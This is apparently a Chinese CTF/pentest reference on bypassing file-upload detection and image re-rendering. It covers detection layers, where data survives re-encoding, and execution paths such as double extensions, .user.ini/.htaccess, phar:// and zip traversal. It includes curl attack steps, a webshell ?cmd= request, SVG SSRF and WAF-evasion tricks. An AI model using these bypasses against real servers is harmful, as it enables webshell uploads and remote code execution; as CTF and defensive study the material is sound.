---
title: "CTF Web - 上传检测与沙箱/二次渲染绕过"
categories: ["web"]
topics:
  - "上传点四层检测与判定顺序"
  - "getimagesize 与 finfo 的解析差异"
  - "二次渲染后图片马存活位置"
  - "上传目录可执行性与多后缀映射"
  - "SVG/PDF/Office 脚本载体与 CDR"
  - "Content-Disposition 与落地路径回显"
signals:
  - "响应含 Content-Type: image/png 但下载后扩展名被改写为 .jpg"
  - "PHP 报 Warning: getimagesize(): PNG file corrupted by ASCII conversion"
  - "上传成功回显 /uploads/2026/12/13/xxx.png 这类带日期目录的路径"
  - "访问上传文件返回 200 但响应体是 PHP 源码原文"
  - "上传后 identify -verbose 显示 PNG 尺寸或 tEXt 块被改写"
  - "响应头出现 X-Content-Type-Options: nosniff 且上传目录返回 403"
  - "返回 413 且响应头含 Server: nginx（client_max_body_size 命中）"
load_when: "存在文件上传点、落地后能否执行不确定时加载：先判断检测在哪一层（扩展名/magic/真解码/AV/CDR），再决定是换载体、换后缀还是换执行入口"
---

# CTF Web - 上传检测与沙箱/二次渲染绕过

> **适用版本**：PHP 8.1–8.3（GD 2.3+ / Imagick 3.7）、nginx 1.24–1.27、Apache httpd 2.4.58–2.4.6x、Tomcat 9/10.1/11、.NET 6/8 + IIS 10、ImageMagick 7.1.x；靶场侧以常见 CTF 上传题与 CMS 中间件为基线。
> **最后更新**：2026-12-13
> **覆盖**：上传点四层检测的判定顺序、magic 与真解码的差异、二次渲染后可存活的数据缝隙、上传目录可执行性与多后缀/多容器映射、SVG/PDF/Office 载体与 CDR 剥离、检测侧字段与可复现验证脚本。
> **参考**：见文末「参考来源」；文中命令、报错文本、版本号均可复现，标注「未验证」处为未在本地复现的行为。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

上传题的 triage 只回答三个问题：检测在哪一层（扩展名 / magic / 真解码 / AV-CDR）、落地文件被谁服务（静态服务器还是应用路由）、有没有第二个入口能读到它（include、`phar://`、模板、图片处理）。下表是可观察证据到判断的映射。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| 响应 `Content-Type: image/png`，但回显路径后缀是 `.jpg`/`.png` 且原后缀消失 | 服务端按白名单重写扩展名（`pathinfo` + 映射表） | 测双后缀与 `.htaccess`/`.user.ini`，或换执行入口 |
| 报错 `Warning: getimagesize(): PNG file corrupted by ASCII conversion` | 只做了 `getimagesize`，未真解码（GD 未加载图像） | 用合法 PNG 头 + 尾部追加即可通过 |
| 报错 `getimagesize(): Error reading image file` 且 0 字节也报同错 | 文件读取路径有问题，或落盘前校验失败 | 先用 1×1 合法 PNG 建立基线 |
| 上传成功，`curl` 取回的文件 `md5` 与上传值不同、尺寸变化 | 发生二次渲染（GD/ImageMagick 重编码） | 换像素域载体（LSB/调色板）而非尾部追加 |
| `curl -I` 取回文件返回 200 且 `Content-Type: application/octet-stream` | 静态服务器直出，未映射到解释器 | 找解析映射（多后缀、`.htaccess`、`PathInfo`） |
| 取回文件 200 且响应体是 `<?php ...` 原文 | 上传目录禁执行（`location ~ \.php$` 未覆盖） | 换目录、换后缀、找 LFI/include 入口 |
| 上传后访问返回 403 且响应头 `X-Content-Type-Options: nosniff` | 静态目录显式禁执行 + 禁止 MIME 嗅探 | 放弃直连执行，转 SSRF/包含/反序列化 |
| 返回 413，`Server: nginx` | `client_max_body_size` 命中，非内容检测 | 压缩载体或分块/分片上传 |
| 返回 JSON `{"code":0,"data":{"url":"/uploads/2026/12/13/x.png"}}` | 路径按日期可预测，扩展名被固定 | 记录命名规则，用时间戳预测他人上传 |
| `identify -verbose` 显示 `png:IHDR` 仍在但 `tEXt`/`iCCP` 被删 | ImageMagick 重编码且带 `-strip` | 数据只能放像素域，或利用 ICC 保留（需实测） |
| 上传 `.svg` 返回 200 且后续页面直接内联渲染 | SVG 未做 CDR，走存储型 XSS 链 | 测 `<script>`、`onload`、`<foreignObject>` 是否被剥 |
| `Server: Microsoft-IIS/10.0` + `X-Powered-By: ASP.NET` | IIS + .NET，扩展名映射由 `web.config` 决定 | 测 `web.config` 上传与 `;.jpg`、`::$DATA`（版本相关） |
| 上传 zip/7z 后同目录出现解压结果 | 存在服务端解压逻辑（常见于主题/插件安装） | 走压缩包路径穿越（`../`）而非图片马 |
| 应用把原图与缩略图分别存储，缩略图访问路径不同 | 原图未被重编码，缩略图才是 | 直接引用原图 URL，避免触发重编码分支 |

判据之外的补充：检测层顺序决定绕过成本。若实现是「先改名再校验 magic」，双后缀与图片头都能过；若是「先 `finfo` 再改名再重编码」，只有像素域载体可行；若再加 AV/CDR，需先确认 CDR 是否只处理缩略图分支。

## 核心知识点

### 检测四层：谁在看什么，顺序为何重要

| 层 | 典型实现 | 攻击者可控输入 | 可观察证据 |
| --- | --- | --- | --- |
| L1 客户端 | `<input accept="image/*">`、JS 后缀检查 | 完全可控（改包即过） | 无服务端痕迹 |
| L2 扩展名 | `pathinfo($n, PATHINFO_EXTENSION)`、黑名单 `php\|phtml\|php5` | 原始 `filename` | 回显路径后缀被改写 |
| L3 类型/magic | `$_FILES['type']`、`finfo_file`、`getimagesize` | multipart 的 `Content-Type`、文件头 | 报错文本与是否接受 |
| L4 内容安全 | AV/ICAP、CDR、二次渲染、图像分类器 | 文件全部字节 | 取回文件哈希变化、尺寸变化 |

顺序错误的典型后果：先 `rename` 再 `finfo`，则 `x.php.jpg` 会被改名为随机名但内容仍是 PHP；先 `finfo` 再 `rename`，则图片头通过后扩展名被固定为 `.png`，需另找执行面。`$_FILES['type']` 来自请求体 multipart 头，**永远不可信**，仅改这一行就能绕过只查它的实现。

### magic 校验的三种实现与差异

`finfo_file()`（libmagic）只读取文件头部与少量偏移做规则匹配，不验证结构完整性：以 `GIF89a` 开头的任意字节都会得到 `image/gif`。`getimagesize()` 稍强：GIF 只校验 6 字节签名，PNG 要求签名 + 完整 IHDR（宽高非 0），因此截断到 8+25 字节的 PNG 也能返回尺寸。GD 的 `imagecreatefrompng()` 才是真解码，会校验 CRC、zlib 流与扫描线长度。

三者的验证命令：

```bash
file -b --mime-type t.bin          # libmagic，等价 finfo_file
php -r 'var_dump(getimagesize($argv[1]));' t.bin
identify -regard-warnings t.bin    # ImageMagick 真解码，坏 CRC 会告警
```

差异点在于「头部合法但结构损坏」的文件：`file` 与 `getimagesize` 放行，`identify`/GD 报 `corrupt image`。上传题若在 `getimagesize` 之后直接 `move_uploaded_file`，图片头 + 任意尾部就是通行证。

### 二次渲染：GD 与 ImageMagick 的存留差异

GD 的往返（`imagecreatefrom*` → `image*`）是**像素重建**：只保留解码出的像素矩阵，所有 ancillary chunk、注释扩展、APP 段、EXIF 全部丢弃，调色板图会被量化到 ≤256 色。因此「尾部追加」必然死在 GD 重编码下，而像素域（LSB、调色板索引低位）可存活。

ImageMagick 的 `convert in.png out.png` 默认**拷贝 profile**（EXIF/ICC/IPTC），IDAT 重压但元数据可能保留；`-strip` 会清空 profile 与注释。JPEG 的 COM 段在 ImageMagick 写回时是否保留随版本与 coder 路径变化，**未验证**，必须用 `exiftool -a -G1 -s out.jpg` 实测。

| 操作 | 尾部追加 | tEXt/iTXt | EXIF/ICC | 像素 LSB | 调色板低位 |
| --- | --- | --- | --- | --- | --- |
| GD 往返 | 丢 | 丢 | 丢 | 存活 | 存活（可能量化） |
| `convert`（无 `-strip`） | 丢 | 不确定，实测 | 通常保留 | 存活 | 存活 |
| `convert -strip` | 丢 | 丢 | 丢 | 存活 | 存活 |
| 仅生成缩略图、原图另存 | 原图存活 | 原图存活 | 原图存活 | 原图存活 | 原图存活 |

关键判断：应用若同时保存原图与缩略图，且页面引用的是原图，则重编码分支根本不参与利用链。

### 图像容器里可放数据的缝隙

- **PNG**：8 字节签名（`89 50 4E 47 0D 0A 1A 0A`）后是 chunk 序列，`IHDR` 必须最先。`tEXt`/`iTXt`/`zTXt` 是合法文本块，CRC 必须重算（`zlib.crc32(type+data)`），否则严格解码器丢弃该块。`IEND`（长度 0）之后的字节在 GD、libpng、浏览器中普遍被忽略，是最稳的追加位。
- **GIF**：`GIF87a`/`GIF89a` 6 字节 + 逻辑屏幕描述符 7 字节即构成「合法」头。注释扩展为 `21 FE <len> <data>`，`imagegif` 重编码会丢；trailer `3B` 之后的字节多数解码器忽略。
- **JPEG**：`FFD8` 起始，`FFE0–FFEF` 是 APPn（EXIF 在 APP1），`FFFE` 是 COM。EOI `FFD9` 之后追加的数据在浏览器与 GD 中被忽略，但部分严格解析器会拒绝。
- **WebP/SVG**：WebP 的 RIFF 容器可在 `EXIF`/`XMP ` chunk 放数据；SVG 是 XML，注释 `<!-- -->` 与自定义命名空间属性都能承载，且不依赖解码。

| 缝隙 | 需要 CRC/长度正确 | GD 重编码存活 | 浏览器渲染不受影响 | 适用 |
| --- | --- | --- | --- | --- |
| PNG IEND 之后 | 否 | 否 | 是 | 只查 magic 的题 |
| PNG tEXt | 是 | 否 | 是 | 只查 `getimagesize` 的题 |
| GIF trailer 之后 | 否 | 否 | 是 | 同上，且头更短 |
| JPEG COM | 否 | 否 | 是 | 只查 `file` 的题 |
| PNG 像素 LSB | 不适用 | 是 | 是 | 真重编码题 |
| ICC profile | 是（块内长度） | 视实现 | 是 | `convert` 无 `-strip` 时 |

### 落地后的执行链：目录可执行性、后缀映射与包含入口

nginx 的 `location ~ \.php$` 只匹配以 `.php` **结尾**的 URI，`shell.php.jpg` 不命中，直接当静态文件返回 200 源码——这是「上传成功但看到源码」的最常见原因。Apache 若用 `AddHandler application/x-httpd-php .php`，则 `mod_mime` 对多扩展名逐个映射，`shell.php.jpg` 仍会交给 PHP handler；若用 `<FilesMatch \.php$>` + `SetHandler`，则不会。

php-fpm 的 `security.limit_extensions` 默认 `.php .phar`，当 nginx 把 `x.jpg` 交给 fpm 时会得到明确报错：

```
Access to the script '/var/www/html/uploads/x.jpg' has been denied (see security.limit_extensions)
```

这条报错是判断「fpm 在跑、但扩展名不在白名单」的强证据，下一步应转多后缀、`.user.ini` 或包含入口。`.user.ini` 的 `auto_prepend_file` 在 CGI/FPM 下生效（`user_ini.filename` 默认 `.user.ini`），前提是上传目录在该脚本的 `doc_root` 内且未被 `open_basedir` 排除。

历史链路（仅作知识，现代版本已封）：`%00` 截断在 PHP 5.3.4 起不再解析；PHP-FPM 的 `PATH_INFO` 下溢 CVE-2019-11043 已在 7.3.11/7.2.24 修复。对 8.1–8.3 目标应把精力放在配置错误（`location` 正则、`try_files` 顺序）而非语言层截断。

### 沙箱 / CDR / AV 的插入点与盲区

CDR（content disarm and reconstruction）不是「检测」，而是**重建**：解析原文件、丢弃活动内容、重新序列化。它对图片意味着必然重编码，因此尾部/文本块类载体死；对 Office 意味着宏、OLE、外部链接被剥；对 PDF 意味着 `/JS`、`/OpenAction`、`/Launch` 被删。盲区在「重建产物是否被真正返回」：很多实现只对缩略图 CDR，原文件另存并直出。

AV/ICAP 的盲区是**扫描对象与执行对象不一致**：扫描 zip 内文件但服务端解压后执行、扫描上传时字节但后续有二次写入、只扫已知扩展名而 `.phtml`/`.phar` 漏扫。检测侧证据包括 `X-Content-Type-Options: nosniff`、`Content-Security-Policy: sandbox`、`Content-Disposition: attachment` 三件套是否齐全——三者齐全说明响应侧做了收敛，直连执行基本无望，应转向包含/反序列化/SSRF。

## 攻击链与解题流程

### Step 1 指纹与上传契约测绘
**目的**：在不触发拦截的前提下拿到「接受什么、拒绝什么、怎么回显」的基线，确定检测层大致位置。
**命令**：

```bash
# 正常上传 + 记录全部响应头与回显路径
curl -sS -i -X POST 'http://T/upload.php' \
  -F 'file=@base.png;type=image/png' | tee up.log

# 取回：对比哈希，判断是否重编码
curl -sS -o back.bin "$(grep -oE '/uploads/[^"]+' up.log | head -1)"
md5sum base.png back.bin; identify base.png back.bin 2>&1
```

**失败分支**：若返回 403 且响应头含 `cf-ray`/`X-Sucuri-ID`，说明是云 WAF 而非业务逻辑，改测 multipart 边界与字段名（见「常见变体」第 8 条）；若返回 302 到登录页，先解决会话，不要在上传体上堆变形。

### Step 2 建立重编码基线
**目的**：确认服务端是否真解码、是否只处理缩略图分支、原图是否原样保存。
**命令**：

```bash
# 三份探针：合法 PNG、合法 GIF、PNG 头 + 尾部标记
python3 - <<'PY'
from PIL import Image
Image.new("RGB",(64,64),(200,30,30)).save("probe.png")
Image.new("P",(64,64)).save("probe.gif")
open("probe_tail.png","wb").write(open("probe.png","rb").read()+b"MARKER1234")
PY
for f in probe.png probe.gif probe_tail.png; do
  curl -sS -X POST 'http://T/upload.php' -F "file=@$f" -o /dev/null -w "$f -> %{http_code}\n"
done
```

**失败分支**：若 `probe_tail.png` 被拒而 `probe.png` 通过，说明有结构校验（真解码或 CRC 校验），直接进入像素域方案；若三者全过但取回哈希都变，说明统一重编码，放弃尾部思路。

### Step 3 载体构造与存活点定位
**目的**：把同一标记放进 4–5 个候选缝隙，用「取回后标记是否还在」反推服务端管线，而不是靠猜。
**命令**：

```bash
python3 probe_upload.py --url 'http://T/upload.php' --base probe.png --out result.json
cat result.json   # 形如 {"tail": false, "text": false, "lsb": true}
```

**失败分支**：若所有位置都 `false` 且取回尺寸变化，说明既重编码又重采样（可能缩放），改用「按缩放后像素重算 LSB」的方案；若取回 404，说明落地路径不可直接访问，转 Step 4 找路由映射。

### Step 4 执行面探测（不依赖后缀直觉）
**目的**：在「文件能落地」之后，确定哪条链路会解释执行它：多后缀、`.user.ini`/`.htaccess`、包含点、`phar://`。
**命令**：

```bash
# 多后缀与配置注入，逐条看响应体是否执行（而不是看状态码）
for n in 'a.php.png' 'a.png.php' 'a.phtml' 'a.phar' '.user.ini' '.htaccess'; do
  printf '%-12s ' "$n"
  curl -sS -o /tmp/r -w '%{http_code} ' -X POST 'http://T/upload.php' -F "file=@probe.png;filename=$n"
  head -c 40 /tmp/r | tr -d '\n'; echo
done
# 若存在 include/模板参数，直接喂路径
curl -sS 'http://T/index.php?page=uploads/2026/12/13/xxxx.png'
```

**失败分支**：若 `.user.ini` 返回 403 但能落地，说明上传目录禁执行且配置注入被拦，改走 LFI（`php://filter`、日志包含）；若 `phar://` 报 `phar error: invalid url or non-existent phar`，检查路径是否被 `realpath` 规整。

### Step 5 触发与取证闭环
**目的**：把「能执行」变成「能稳定取数」，并同步记录检测侧证据，便于换路径时对比。
**命令**：

```bash
# 时间盲验证（无回显时最先做）：sleep 与 && 组合，测 3 次取中位数
for i in 1 2 3; do curl -sS -o /dev/null -w '%{time_total}\n' \
  'http://T/uploads/x.png?cmd=1;sleep%203'; done
# 有回显则直接读；无回显写文件到可访问目录
curl -sS 'http://T/uploads/x.png?cmd=id'
```

**失败分支**：若延迟稳定但读不到输出，说明 stdout 未回传，改 DNS/HTTP 外带或写文件；若延迟波动大（>2s 抖动），改用 `ping -c 3 127.0.0.1` 或写文件后二次读取，避免把网络抖动当注入成功。

## 常见变体与绕过

1. **双后缀 + 映射错位** → 适用：Apache `AddHandler` 或 nginx `location` 正则只匹配结尾 → 与主线差异：不换内容，只换文件名，成本最低，先试 `x.php.jpg`、`x.php%00.png`、`x.php;.png`。
2. **配置注入**（`.htaccess` / `.user.ini` / `web.config`）→ 适用：上传目录可写且允许点文件、Apache `AllowOverride All` 或 PHP-FPM 读 `.user.ini` → 差异：把「执行」从文件名转移到目录配置，绕开扩展名白名单。
3. **纯头图片马**（`GIF89a` + 6 字节 + 任意内容）→ 适用：只做 `finfo`/`getimagesize` → 差异：不追求渲染成功，只追求 magic 通过；被 GD 真解码时会失败。
4. **尾部追加**（`IEND` 后、`3B` 后、`FFD9` 后）→ 适用：只查头、不做重编码 → 差异：零 CRC 成本，但死得最快，用于快速判定是否重编码。
5. **文本块 / COM 段**（`tEXt`、`iTXt`、JPEG COM）→ 适用：结构校验但不重编码，或 ImageMagick 未加 `-strip` → 差异：需要正确的 chunk 长度与 CRC，能过 `pngcheck`，但不能过任何重编码。
6. **像素域（LSB / 调色板索引）** → 适用：GD/ImageMagick 强制重编码但保留尺寸 → 差异：需要缩放对齐，验证方式是「取回后按同算法读回」，失败时优先怀疑重采样而非算法。
7. **SVG 作为脚本载体** → 适用：允许 `.svg` 且页面内联渲染 → 差异：不追求服务端执行，转存储型 XSS/SSRF（`<image href="http://169.254.169.254/...">`）；检测侧看 `Content-Disposition` 与 CSP 是否限制。
8. **multipart 字段名/边界混淆** → 适用：WAF 只解析标准 `file` 字段 → 差异：改字段名（`upload`、`files[]`）、加重复字段、`boundary` 加引号，让 WAF 看不到内容而框架能取到。
9. **`phar://` 触发反序列化** → 适用：存在 `file_exists`/`getimagesize`/`md5_file` 等对用户路径调用的点，PHP 8.1–8.3 读取端仍解析 metadata → 差异：上传的不再是 shell，而是带 metadata 的 phar；生成需 `phar.readonly=0` 或手工构造结构。
10. **压缩包落地 + 解压穿越** → 适用：主题/插件安装、`unzip` 后写盘 → 差异：绕过图片检测，直接写 `.php` 到 web 根；检测侧看解压目标路径是否做 `realpath` 前缀校验。
11. **原图/缩略图分支分离** → 适用：应用保存两份 → 差异：引用原图 URL，避免 CDR；验证方式是分别请求两个 URL 比 md5。
12. **`Content-Type` 与 `filename*` 编码**（RFC 5987/6266）→ 适用：WAF 与框架对 `filename` 解码层数不同 → 差异：用 `filename*=UTF-8''x%2ephp` 或百分号编码，让过滤看到 `%2e` 而落盘看到 `.`。

## 工具与脚本模板

| 工具 | 用途 | 关键参数 |
| --- | --- | --- |
| `file` / `finfo` | 复现服务端 libmagic 判定 | `file -b --mime-type`、`file -k` 看匹配偏移 |
| `identify`（ImageMagick） | 真解码、查 chunk 与 profile | `-verbose`、`-regard-warnings`、`-format '%n %[colorspace]'` |
| `exiftool` | 枚举 EXIF/XMP/ICC，判断重编码后残留 | `-a -G1 -s`、`-ee`、`-b -ICC_Profile` |
| `pngcheck` | 校验 chunk 结构与 CRC | `-v`、`-t`（chunk 类型列表） |
| `gifsicle` | 构造/改写 GIF 注释扩展与帧 | `--comment`、`--info`、`--no-extensions` |
| `jpegtran` | 无损改写 JPEG 结构段 | `-copy all`、`-verbose` |
| `Pillow`（PIL） | 生成探针、LSB 读写、批量重编码对照 | `Image.new`、`save(optimize=True)`、`Image.open` |
| `binwalk` | 定位嵌入文件与压缩流 | `-e`、`-A`（熵分析） |
| `olevba`（oletools） | Office 宏与 OLE 结构检查 | `olevba -a doc.docm`、`oleid` |
| `qpdf` / `pdf-parser.py` | PDF 对象与 `/JS`、`/OpenAction` 枚举 | `qpdf --qdf`、`pdf-parser --search /JS` |
| `clamscan` | 本地模拟 AV 命中，验证是否被杀 | `clamscan -d sig.ndb --detect-pua` |
| `yara` | 用静态规则自测载体是否命中 | `yara -s rules.yar sample` |
| `phpggc` | 生成 phar metadata 载荷链 | `-p phar`、`-f`（fast destruct） |
| `curl` | multipart 精确控制（字段名/文件名/类型） | `-F 'file=@x;filename=y;type=image/png'` |

可复制的探针脚本：把同一标记放进 4 个候选缝隙，逐个上传并取回，输出存活矩阵。输入为一张合法 PNG 与上传 URL，输出 JSON；`lsb` 分支演示像素域写入与读回。

```python
#!/usr/bin/env python3
# probe_upload.py —— 上传管线存活点探针（仅用于自有靶场/授权测试）
# 用法: python3 probe_upload.py --url http://T/upload.php --base probe.png
# 输出: {"tail": bool, "text": bool, "gif_comment": bool, "lsb": bool, "reencoded": bool}
import argparse, io, json, zlib, hashlib, requests
from PIL import Image

MARK = b"CTFPROBE_7f3a"          # 固定标记，便于精确查找
TEXT = b"Comment\x00" + MARK      # tEXt 的 keyword\0text 结构


def png_chunk(typ: bytes, data: bytes) -> bytes:
    """拼一个合法 PNG chunk：长度 + 类型 + 数据 + CRC32(类型+数据)"""
    return len(data).to_bytes(4, "big") + typ + data + zlib.crc32(typ + data).to_bytes(4, "big")


def variants(png: bytes) -> dict:
    """四个候选缝隙：IEND 之后、tEXt 块、GIF 注释扩展、像素 LSB"""
    gif = Image.new("P", (32, 32), 0)
    gif.info["comment"] = MARK.decode()          # Pillow 会写成 GIF 注释扩展
    buf = io.BytesIO(); gif.save(buf, "GIF")
    return {
        "tail": png + MARK,                       # 尾部追加：任何真重编码都会丢
        "text": png[:8] + png_chunk(b"tEXt", TEXT) + png[8:],  # IHDR 之后插入
        "gif_comment": buf.getvalue(),            # 注释扩展，GD 重编码会丢
        "lsb": lsb_encode(png),                   # 像素域：只有重编码才可能保留
    }


def lsb_encode(png: bytes) -> bytes:
    """把标记长度与内容写进最低位；重编码/缩放都会破坏，用作'是否重采样'的探针"""
    im = Image.open(io.BytesIO(png)).convert("RGB")
    bits = "".join(f"{b:08b}" for b in len(MARK).to_bytes(2, "big") + MARK)
    px = im.load()
    for i, bit in enumerate(bits):
        x, y = i % im.width, i // im.width
        r, g, b = px[x, y]
        px[x, y] = ((r & 0xFE) | int(bit), g, b)
    out = io.BytesIO(); im.save(out, "PNG")
    return out.getvalue()


def lsb_decode(data: bytes) -> bytes:
    im = Image.open(io.BytesIO(data)).convert("RGB")
    px = im.load()
    bits = "".join(str(px[i % im.width, i // im.width][0] & 1) for i in range((2 + 32) * 8))
    raw = bytes(int(bits[i:i + 8], 2) for i in range(0, len(bits), 8))
    return raw[2:2 + int.from_bytes(raw[:2], "big")]


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True); ap.add_argument("--base", required=True)
    ap.add_argument("--field", default="file")
    ap.add_argument("--out", default="result.json")
    a = ap.parse_args()

    png = open(a.base, "rb").read()
    result, served = {}, {}
    for name, blob in variants(png).items():
        # 文件名固定为 png，迫使服务端只按内容处理，避免扩展名分支干扰
        r = requests.post(a.url, files={a.field: ("probe.png", blob, "image/png")}, timeout=15)
        result[name] = (r.status_code == 200)
        if not result[name]:
            continue
        # 取回地址优先用响应 JSON 里的 url，其次用正则；这里假设回显 URL 可直接 GET
        import re
        m = re.search(r'"(?:url|path)"\s*:\s*"([^"]+)"', r.text)
        if not m:
            continue
        got = requests.get(requests.compat.urljoin(a.url, m.group(1)), timeout=15).content
        served[name] = {"alive": MARK in got, "md5": hashlib.md5(got).hexdigest(),
                        "w": Image.open(io.BytesIO(got)).width if got[:8] == png[:8] else None}

    reencoded = bool(served) and all(not v["alive"] for k, v in served.items() if k != "lsb")
    print(json.dumps({"upload_ok": result, "served": served, "reencoded": reencoded},
                     indent=2, ensure_ascii=False))
    open(a.out, "w", encoding="utf-8").write(
        json.dumps({"upload_ok": result, "served": served}, indent=2, ensure_ascii=False))


if __name__ == "__main__":
    main()
```

脚本读数：`tail`/`text`/`gif_comment` 任一为 true 说明无重编码，直接换执行面；仅 `lsb` 为 true 说明重编码但未缩放，转像素域载荷；全为 false 说明重编码且重采样，需按取回尺寸重新对齐 LSB，或改走 SVG/PDF/配置注入路线。

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 把 `$_FILES['type']` 当服务端校验 | 只改 multipart 的 `Content-Type` 就通过，误判「无检测」 | 用 `curl -F 'file=@x.php;type=image/png'` 上传裸 PHP，看是否仍拒绝 |
| 误以为 `getimagesize` 会解码 | 尾部追加通过后立刻认为「无重编码」 | 取回文件比 `md5sum` 与 `identify -format '%wx%h'`，两者变化即重编码 |
| 在 GD 重编码题里死磕尾部追加 | 标记一直丢失，误判「上传未成功」 | `grep -c CTFPROBE` 检查取回字节；同时打印响应码确认 200 |
| 忽略缩略图/原图双存储 | 原图带标记存活，缩略图不带，结论反复 | 分别请求两个 URL，各自 md5 与标记检查 |
| 把 403 当「文件被删」 | 实际是目录禁执行或 WAF 拦 GET | `curl -I` 看 `Server`、`X-Content-Type-Options`、拦截页特征 |
| `.htaccess` 上传成功但无效 | 返回 200 却未生效 | `AllowOverride None` 时 Apache 忽略该文件；查 `error_log` 中 `/.htaccess` 相关告警 |
| `phar://` 路径被 `realpath` 破坏 | 报 `phar error: invalid url or non-existent phar` | 用相对路径与 `./` 变体对比；确认入口函数是否先调 `realpath` |
| 用 `sleep` 判注入但网络抖动大 | 误报/漏报交替 | 3 次取中位数，且与 `time_total` 基线差 >2s 才算命中 |
| 上传后立刻用浏览器访问，命中缓存 | 看到旧文件，误判覆盖失败 | 加 `?v=$(date +%s)` 或 `curl -H 'Cache-Control: no-cache'` |

## 进阶方向

1. **CDR 实现差异**：读 ImageMagick `policy.xml` 与 `-strip`/`-define` 行为，自己搭 `convert` 与 `vips` 两条管线对比同一载体的存活率，形成「缝隙 × 管线」矩阵。
2. **容器解析细节**：从 PNG 规范（chunk 顺序、CRC、IDAT 压缩流）与 libjpeg 的 marker 处理入手，理解为什么某些畸形文件能过 `getimagesize` 却过不了 GD。
3. **服务端图像处理攻击面**：ImageMagick 的 `svg:`/`msl:`/`ephemeral:` 伪协议与 `policy.xml` 的约束边界，属 SSRF/命令执行链而非上传链，但与「上传后处理」共用入口。
4. **反序列化入口**：`phar://`、`unserialize`、模板编译缓存，重点读 PHP 8.1–8.3 对 `phar` metadata 的处理变化与 `phar.readonly` 的实际约束。
5. **检测工程**：把本文的探针矩阵改成回归测试，对 YARA/ClamAV/自建分类器各跑一遍，记录「哪些缝隙能被静态层看到」，这比记 payload 更有迁移价值。

## 参考来源

- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html) （访问于 2026-12-13）
- [PortSwigger - File upload vulnerabilities](https://portswigger.net/web-security/file-upload) （访问于 2026-12-13）
- [PHP Manual - getimagesize](https://www.php.net/manual/en/function.getimagesize.php) （访问于 2026-12-13）
- [PHP Manual - move_uploaded_file](https://www.php.net/manual/en/function.move-uploaded-file.php) （访问于 2026-12-13）
- [PHP Manual - php-fpm 配置（security.limit_extensions）](https://www.php.net/manual/en/install.fpm.configuration.php) （访问于 2026-12-13）
- [ImageMagick - Security Policy](https://imagemagick.org/script/security-policy.php) （访问于 2026-12-13）
- [PNG Specification (W3C)](https://www.w3.org/TR/png-3/) （访问于 2026-12-13）
- [oletools - olevba/oleid 文档](https://github.com/decalage2/oletools) （访问于 2026-12-13）
